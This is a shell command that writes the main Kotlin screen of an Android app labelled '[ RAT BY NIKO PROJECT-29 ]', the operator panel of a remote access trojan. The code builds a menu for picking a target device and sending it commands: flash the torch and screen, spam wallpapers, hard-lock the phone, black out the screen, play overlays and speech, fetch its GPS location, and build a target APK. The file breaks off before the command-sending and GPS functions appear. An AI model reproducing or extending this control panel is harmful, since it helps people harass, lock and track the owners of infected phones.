cd ~/nikxcontrol
cat > app/src/main/java/com/nikoxrat/control/MainActivity.kt << 'EOF'
package com.nikoxrat.control

import android.content.Intent
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Bundle
import android.view.Gravity
import android.view.View
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .addInterceptor { chain ->
            val req = chain.request().newBuilder()
                .header("User-Agent", "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")
                .build()
            chain.proceed(req)
        }
        .build()
    private val devices = mutableListOf<JSONObject>()
    private lateinit var targetSpinner: Spinner

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (!getSharedPreferences("nikx", MODE_PRIVATE).getBoolean("logged", false)) {
            startActivity(Intent(this, LoginActivity::class.java)); finish(); return
        }
        buildUi()
        loadDevices()
    }

    private fun buildUi() {
        val scroll = ScrollView(this).apply { setBackgroundColor(Color.parseColor("#FDF4DD")) }
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(36, 60, 36, 60)
        }

        root.addView(TextView(this).apply {
            text = "[ RAT BY NIKO PROJECT-29 ]"
            textSize = 17f
            setTextColor(Color.parseColor("#0B0B12"))
            setTypeface(null, Typeface.BOLD)
        })
        root.addView(TextView(this).apply {
            text = "NikoOffiaciall SR ||"
            textSize = 14f
            setTextColor(Color.parseColor("#0B0B12"))
            setTypeface(null, Typeface.BOLD)
            setPadding(0, 0, 0, 4)
        })
        root.addView(TextView(this).apply {
            text = "ROLE: DEVELOPER X BOSS"
            textSize = 11f
            setTextColor(Color.parseColor("#EF4444"))
            setTypeface(null, Typeface.BOLD)
            setPadding(0, 0, 0, 22)
        })

        root.addView(TextView(this).apply {
            text = "TARGET DEVICE"
            textSize = 11f
            setTextColor(Color.parseColor("#64748B"))
            setTypeface(null, Typeface.BOLD)
        })
        targetSpinner = Spinner(this).apply {
            background = GradientDrawable().apply {
                setColor(Color.WHITE)
                cornerRadius = 16f
                setStroke(5, Color.parseColor("#0B0B12"))
            }
        }
        val spLp = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 120)
        spLp.setMargins(0, 6, 0, 26)
        root.addView(targetSpinner, spLp)

        card(root, "FLASHLIGHT / SENTER", "SENTER OFFLINE", withSwitch = true) { on ->
            sendCmd(currentTarget(), if (on) "flash_on" else "flash_off", "")
        }
        card(root, "LCD EFFECT", "Tap untuk kedip layar", withSwitch = true) { on ->
            sendCmd(currentTarget(), if (on) "lcd_on" else "lcd_off", "")
        }
        card(root, "SPAM WALLPAPER", "Tap > SPAM") {
            sendCmd(currentTarget(), "wallpaper", "https://picsum.photos/1080/1920")
        }
        card(root, "LOCK HARD", "Tap > LOCK", isLock = true)
        card(root, "BLACK SCREEN", "Tap > FLASH", isBlack = true)
        card(root, "VIDEO OVERLAY ON", "Tap > ON") { showVideoDialog() }
        card(root, "VIDEO OVERLAY OFF", "Tap > OFF") { sendCmd(currentTarget(), "overlay_off", "") }
        card(root, "SUARA TTS", "Tap > TTS") { showTtsDialog() }
        card(root, "GPS TARGET", "Tap > LOKASI") { fetchGps(currentTarget()) }
        card(root, "AUTO MODIFIKASI", "Tap > BUILD APK TARGET") { showAutoModDialog() }

        root.addView(Button(this).apply {
            text = "LOGOUT"
            setTextColor(Color.WHITE)
            setTypeface(null, Typeface.BOLD)
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#EF4444"))
                cornerRadius = 18f
                setStroke(5, Color.parseColor("#0B0B12"))
            }
            layoutParams = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 110).apply { setMargins(0, 20, 0, 0) }
            setOnClickListener {
                getSharedPreferences("nikx", MODE_PRIVATE).edit().putBoolean("logged", false).apply()
                startActivity(Intent(this@MainActivity, LoginActivity::class.java)); finish()
            }
        })

        scroll.addView(root)
        setContentView(scroll)
    }

    private fun card(parent: LinearLayout, title: String, sub: String,
                      withSwitch: Boolean = false, isLock: Boolean = false, isBlack: Boolean = false,
                      onTap: ((Boolean) -> Unit)? = null) {
        val row = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(22, 22, 22, 22)
            background = GradientDrawable().apply {
                setColor(Color.WHITE)
                cornerRadius = 22f
                setStroke(5, Color.parseColor("#0B0B12"))
            }
            elevation = 8f
        }
        val ico = TextView(this).apply {
            text = when { isLock -> "🔒"; isBlack -> "⬛"; else -> "⚡" }
            textSize = 20f
            gravity = Gravity.CENTER
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#F6C56B"))
                cornerRadius = 14f
                setStroke(4, Color.parseColor("#0B0B12"))
            }
            layoutParams = LinearLayout.LayoutParams(96, 96)
        }
        row.addView(ico)

        val textCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f).apply { setMargins(20, 0, 0, 0) }
        }
        textCol.addView(TextView(this).apply {
            text = title
            textSize = 14f
            setTextColor(Color.parseColor("#0B0B12"))
            setTypeface(null, Typeface.BOLD)
        })
        textCol.addView(TextView(this).apply {
            text = sub
            textSize = 10f
            setTextColor(Color.parseColor("#64748B"))
        })
        row.addView(textCol)

        if (withSwitch) {
            val sw = Switch(this)
            sw.setOnCheckedChangeListener { _, checked -> onTap?.invoke(checked) }
            row.addView(sw)
        } else {
            row.addView(TextView(this).apply {
                text = "›"
                textSize = 20f
                setTextColor(Color.parseColor("#0B0B12"))
                setTypeface(null, Typeface.BOLD)
            })
        }

        if (onTap != null && !withSwitch) {
            row.setOnClickListener { if (isLock) showLockDialog() else onTap.invoke(false) }
        } else if (isLock) {
            row.setOnClickListener { showLockDialog() }
        }

        val lp = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
        lp.setMargins(0, 0, 0, 22)
        parent.addView(row, lp)
    }
EOF
